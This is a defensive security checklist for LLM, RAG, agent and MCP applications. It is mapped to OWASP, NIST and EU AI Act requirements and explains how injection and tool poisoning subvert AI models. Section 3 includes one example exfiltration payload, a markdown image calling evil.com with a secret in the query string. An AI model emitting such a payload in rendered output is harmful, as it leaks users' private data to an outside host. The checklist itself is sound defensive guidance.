# 11 — AI, LLM & Agent Security

For any product that calls an LLM, does retrieval (RAG), lets a model use tools, runs AI agents, or exposes/consumes MCP servers. Maps to the **OWASP Top 10 for LLM Applications (2025)**, the **OWASP Top 10 for Agentic Applications (2026)**, **NIST AI RMF** + **NIST AI 600-1** (GenAI profile), **ISO/IEC 42001**, and the **EU AI Act**.

> Core mental model: **an LLM is an untrusted, persuadable component.** Anything it reads can steer it, and anything it can do, an attacker who controls its input can make it do. Put the security boundary *around* the model (permissions, validation, confirmation), never *inside* the prompt.

---

## 1. OWASP Top 10 for LLM Applications (2025) Cross-Check

- [ ] `[CRITICAL]` **LLM01 Prompt Injection** — direct (user) and indirect (documents, web pages, emails, tool results)
- [ ] `[HIGH]` **LLM02 Sensitive Information Disclosure** — PII, secrets, other tenants' data in outputs
- [ ] `[HIGH]` **LLM03 Supply Chain** — models, adapters, datasets, model hubs, plugins
- [ ] `[HIGH]` **LLM04 Data and Model Poisoning** — training, fine-tuning, and RAG corpora
- [ ] `[CRITICAL]` **LLM05 Improper Output Handling** — model output used in HTML, SQL, shell, URLs, code
- [ ] `[CRITICAL]` **LLM06 Excessive Agency** — too many tools, too much permission, too much autonomy
- [ ] `[MEDIUM]` **LLM07 System Prompt Leakage** — assume the system prompt *will* leak; put nothing secret in it
- [ ] `[HIGH]` **LLM08 Vector and Embedding Weaknesses** — cross-tenant retrieval, embedding inversion, poisoned chunks
- [ ] `[MEDIUM]` **LLM09 Misinformation** — hallucinated facts, fake citations, overreliance
- [ ] `[HIGH]` **LLM10 Unbounded Consumption** — cost blow-ups, denial of wallet, model extraction

## 2. OWASP Top 10 for Agentic Applications (2026) Cross-Check

- [ ] `[CRITICAL]` **ASI01 Agent Goal Hijack**
- [ ] `[CRITICAL]` **ASI02 Tool Misuse & Exploitation**
- [ ] `[CRITICAL]` **ASI03 Identity & Privilege Abuse**
- [ ] `[HIGH]` **ASI04 Agentic Supply Chain Vulnerabilities** (tools, MCP servers, skills, plugins)
- [ ] `[CRITICAL]` **ASI05 Unexpected Code Execution (RCE)**
- [ ] `[HIGH]` **ASI06 Memory & Context Poisoning**
- [ ] `[HIGH]` **ASI07 Insecure Inter-Agent Communication**
- [ ] `[HIGH]` **ASI08 Cascading Failures**
- [ ] `[MEDIUM]` **ASI09 Human-Agent Trust Exploitation**
- [ ] `[HIGH]` **ASI10 Rogue Agents**

---

## 3. Prompt Injection Defenses

There is no complete fix for prompt injection. Design so a successful injection does little damage.

- [ ] `[CRITICAL]` Untrusted content (user input, retrieved docs, web pages, emails, tool output) is clearly delimited and never given authority to change instructions
- [ ] `[CRITICAL]` The model's permissions are limited to what the **current end user** may do — an injected instruction can't exceed the user's rights
- [ ] `[CRITICAL]` High-impact actions (send, pay, delete, publish, share externally, change permissions) require **human confirmation** showing the exact action and arguments
- [ ] `[HIGH]` "Lethal trifecta" avoided: never combine (1) access to private data, (2) exposure to untrusted content, and (3) an outbound channel (HTTP calls, email, rendered links/images) in one agent without a hard control on at least one
- [ ] `[HIGH]` Markdown/HTML rendering of model output blocks remote images and auto-loading links (a classic exfiltration channel: `![x](https://evil.com/?q=SECRET)`)
- [ ] `[MEDIUM]` Input/output classifiers or guard models used as *defense in depth*, not as the only control
- [ ] `[MEDIUM]` Injection regression tests run on every prompt or model change (see file 07 §5b)

## 4. Output Handling

- [ ] `[CRITICAL]` Model output treated like user input: HTML-escaped before rendering, parameterized before SQL, never passed to `eval`, shell, or `dangerouslySetInnerHTML`
- [ ] `[HIGH]` Structured output (JSON schema / tool schemas) validated server-side with a real schema validator; invalid output rejected, not "repaired" silently
- [ ] `[HIGH]` URLs produced by the model checked against an allow-list before fetching (SSRF) or displaying (phishing)
- [ ] `[HIGH]` Model-generated code executed only in a sandbox (container/VM/WASM) with no network or secrets by default, CPU/memory/time limits

## 5. Tools, Function Calling & Agents

- [ ] `[CRITICAL]` Each tool has the **narrowest** capability possible (`read_invoice(id)` beats `run_sql(query)`)
- [ ] `[CRITICAL]` Tools execute with the **end user's identity and permissions** (delegated, scoped tokens), never a shared admin/service credential
- [ ] `[CRITICAL]` Every tool call is authorized server-side exactly like an API call (tenant scoping, ownership checks)
- [ ] `[HIGH]` Tool arguments validated against a schema and business rules before execution
- [ ] `[HIGH]` Destructive or external-facing tools require explicit confirmation; read-only tools can run freely
- [ ] `[HIGH]` Agent loops bounded: max steps, max tool calls, max tokens, wall-clock timeout, budget cap per run and per user
- [ ] `[HIGH]` Every agent action logged: prompt hash, tool, arguments, result summary, user, tenant, cost — for audit and incident response
- [ ] `[HIGH]` Kill switch to disable an agent, a tool, or a model provider instantly
- [ ] `[MEDIUM]` Multi-agent systems authenticate messages between agents; one agent's output is untrusted input to the next (ASI07)
- [ ] `[MEDIUM]` Failure of one agent or tool degrades gracefully instead of cascading (circuit breakers, ASI08)

## 6. MCP (Model Context Protocol) Servers & Clients

**If you build an MCP server:**
- [ ] `[CRITICAL]` Remote servers use OAuth 2.1 authorization as the MCP spec requires; tokens are audience-bound to your server and **never passed through** to downstream APIs (no token passthrough)
- [ ] `[HIGH]` Each tool enforces the caller's permissions; no "god-mode" tools
- [ ] `[HIGH]` Tool descriptions are accurate and minimal (descriptions are read by the model and can mislead it)
- [ ] `[HIGH]` Input validation, rate limiting, and audit logging per tool call
- [ ] `[MEDIUM]` Local (stdio) servers don't open network listeners; HTTP servers validate `Origin` and bind to localhost when meant to be local (DNS rebinding)

**If you consume MCP servers / skills / plugins:**
- [ ] `[CRITICAL]` Only install from trusted sources; review the tool list, descriptions, and code before enabling
- [ ] `[HIGH]` Pin versions; re-review on update (a benign server can turn malicious — "rug pull")
- [ ] `[HIGH]` Watch for **tool poisoning**: hidden instructions in tool descriptions or results
- [ ] `[HIGH]` Separate high-trust servers (email, files, payments) from low-trust ones (web browsing) — don't let a browsing tool's content drive a payments tool

## 7. RAG & Vector Stores

- [ ] `[CRITICAL]` Retrieval filtered by **tenant and user permissions** at query time (metadata filters or per-tenant indexes) — the LLM must never see chunks the user can't access
- [ ] `[HIGH]` Ingestion pipeline validates sources; untrusted documents marked as untrusted; poisoned-content detection where feasible
- [ ] `[HIGH]` Deleting a source document deletes its chunks and embeddings (GDPR/NDPA erasure applies to vectors too)
- [ ] `[MEDIUM]` Vector DB not publicly reachable; API keys scoped; encryption at rest
- [ ] `[MEDIUM]` Citations shown to users so answers can be verified (reduces LLM09 risk)

## 8. Data Protection & Privacy

- [ ] `[HIGH]` Data sent to model providers minimized and classified; Restricted data (BVN/NIN, health, card data) stripped or tokenized unless contractually covered
- [ ] `[HIGH]` Provider settings reviewed: zero/limited data retention, no training on your data, region/residency
- [ ] `[HIGH]` Prompts and completions in logs treated as sensitive (they contain user data); retention and access controls applied
- [ ] `[HIGH]` Privacy policy discloses AI processing and sub-processors (model providers)
- [ ] `[MEDIUM]` DPIA completed for AI features processing personal data at scale (NDPA/GAID, GDPR)
- [ ] `[MEDIUM]` Users can opt out of their data being used for fine-tuning or evaluation

## 9. Cost & Availability (Unbounded Consumption)

- [ ] `[HIGH]` Per-user and per-tenant rate limits and monthly token/cost budgets with hard caps
- [ ] `[HIGH]` Max input size and max output tokens enforced server-side
- [ ] `[MEDIUM]` Billing alerts on the provider account; anomaly alerts on usage spikes
- [ ] `[MEDIUM]` Fallback provider/model or graceful degradation when the provider is down or rate-limited
- [ ] `[MEDIUM]` Caching (prompt caching, response caching for identical safe queries) to cut cost and latency

## 10. Models & Supply Chain

- [ ] `[HIGH]` Models, adapters and datasets come from trusted sources; hashes/signatures verified
- [ ] `[HIGH]` Load model weights in safe formats (**safetensors**), never untrusted pickle files (`torch.load` on untrusted files = code execution)
- [ ] `[MEDIUM]` AI-BOM / model card recorded: model name, version, provider, training data notes, evaluation results
- [ ] `[MEDIUM]` Model version pinned in production; upgrades go through the evaluation suite first

## 11. Evaluation, Monitoring & Human Oversight

- [ ] `[HIGH]` Offline evaluation set (quality, safety, injection, bias) gates every model/prompt release
- [ ] `[HIGH]` Production monitoring: refusal rate, error rate, cost, latency, flagged outputs, user feedback
- [ ] `[MEDIUM]` Human review queue for low-confidence or high-impact outputs
- [ ] `[MEDIUM]` UI tells users when they're interacting with AI and when content is AI-generated (EU AI Act Art. 50 applies from 2 Aug 2026)

## 12. AI Governance

- [ ] `[HIGH]` AI system inventory: purpose, model, data, owner, risk level
- [ ] `[HIGH]` Risk classification against the **EU AI Act** where it applies (prohibited / high-risk / limited-risk transparency / minimal) — high-risk Annex III obligations apply from 2 Dec 2027
- [ ] `[MEDIUM]` Risk management aligned to **NIST AI RMF** (Govern, Map, Measure, Manage) with the **AI 600-1** GenAI profile
- [ ] `[MEDIUM]` **ISO/IEC 42001** AI management system if customers require certification
- [ ] `[MEDIUM]` Staff AI acceptable-use policy (which tools are approved, what data may be pasted)
- [ ] `[LOW]` AI incident process: how to report, roll back a model/prompt, and notify users

---

## Tools Summary

| Purpose | Tools |
|---|---|
| Red teaming / eval | promptfoo, garak, PyRIT, Giskard, Inspect |
| Guardrails | NeMo Guardrails, Llama Guard, provider moderation APIs |
| Tracing / observability | Langfuse, Arize Phoenix, OpenTelemetry GenAI semantic conventions |
| Sandboxing code | Firecracker/gVisor containers, E2B, WASM runtimes |
| Model file safety | safetensors, ModelScan |

## References
- OWASP Top 10 for LLM Applications (2025); OWASP Top 10 for Agentic Applications (2026); OWASP AISVS
- NIST AI RMF 1.0 and NIST AI 600-1 (Generative AI Profile)
- MCP specification — Security Best Practices and Authorization sections
- EU AI Act (Reg. 2024/1689) and AI Omnibus (Reg. 2026/1744)
- ISO/IEC 42001:2023
